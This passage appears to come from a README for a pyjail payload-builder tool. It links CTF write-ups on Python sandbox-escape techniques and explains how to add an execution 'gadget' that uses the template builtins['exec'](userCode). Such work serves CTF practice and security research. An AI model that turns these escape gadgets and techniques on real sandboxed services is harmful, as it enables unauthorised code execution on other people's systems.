- **[SECCON 2025 Quals excepython](https://jia.je/ctf-writeups/2025-12-13-seccon-ctf-2025-quals/excepython.html)** — Exception persistence + `\x2e` format string dot bypass.
- **[jailCTF 2025 one](https://jia.je/ctf-writeups/misc/pyjail/jailctf-2025-one.html)** — Single-dot `__getattribute__` lambda wrapper.
- **[hxp 39C3 CTF sponsored](https://jia.je/ctf-writeups/misc/pyjail/hxp-39c3-ctf-sponsored.html)** — List comprehension state machine for `.,(+)` ≤ 1.
- **[bluehens pyjail escape](https://halb.it/posts/bluehens-pyjail/)** — Fullwidth Unicode bypass + symbol-only number construction.
- **[Pepsipu's Albatross](https://blog.pepsipu.com/posts/albatross-redpwnctf)** — Detailed subclass walk explanation.
- **[CryptoCat's Build Yourself In](https://cryptocat.me/blog/ctf/2021/htb-cyber-apocalypse/misc/build_yourself_in/)** — Basic subclass enumeration for flag recovery.
- **[idekCTF 2022 Pyjail](https://crazymanarmy.github.io/2023/01/18/idek-2022-CTF-Pyjail-Pyjail-Revenge-Writeup/)** — Blocklist bypass via function globals.
- **[delroth's NdH 2013 escape](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)** — Classic code object construction + context manager traceback escape.

### Python Sandbox Escape Reference

- **[PicoCTF Python Eval 5](https://www.gilgalab.com/blog/2013/05/06/Write-up-PicoCTF-python-eval-5.html)** — Subclass indexing to find `linecache` in `catch_warnings.__init__.__globals__`.
- **[Gilgalab writeup](https://www.gilgalab.com/blog/2013/05/06/Write-up-PicoCTF-python-eval-5.html)** — Builtins dictionary manipulation to bypass 50-char limit.
- **[CTFtime TJCTF 2018 The Abyss](https://ctftime.org/writeup/10822)** — Code object construction to bypass `__` word filter.
- **[CTFtime writeup](https://ctftime.org/writeup/10822)** — `func_code` bytecode manipulation.
- **[SuperStormer osujail](https://github.com/SuperStormer/writeups/tree/master/osugamingctf_2024/osujail)** — Code object `.replace()` to update `co_names`/`co_consts`/`co_code`.
- **[maple3142 Just a pyjail](https://github.com/maple3142/My-CTF-Challenges/blob/master/TSJ%20CTF%202022/Just%20a%20pyjail/README.md)** — Generator frame + marshal code deserialization + arbitrary memory read/write via `LOAD_CONST` OOB.

---

## Development

```bash
bun run dev          # dev server (port 5173)
bun run typecheck    # TypeScript check
bun run lint         # ESLint
bun run build        # production build → docs/
```

### Adding a Finder Gadget

1. Create entries in the appropriate category file under `src/payloads/finder/gadgets/`:

```ts
// src/payloads/finder/gadgets/execute.ts
{
  id: 'execute_my_gadget',
  description: 'My custom execution gadget',
  produces: 'execute',
  requires: { builtins: 'builtins' },
  template: "{builtins}['exec']({userCode})",
  priority: 0,
  minPython: '3.9',
}
```

2. The gadget is automatically registered via `registerAllGadgets()` — no import needed (barrel file auto-includes from the array).

3. Run verification:
```bash
bun run typecheck && bun run lint && bun run build
```

---

See `AGENTS.md` for full development and deployment instructions.
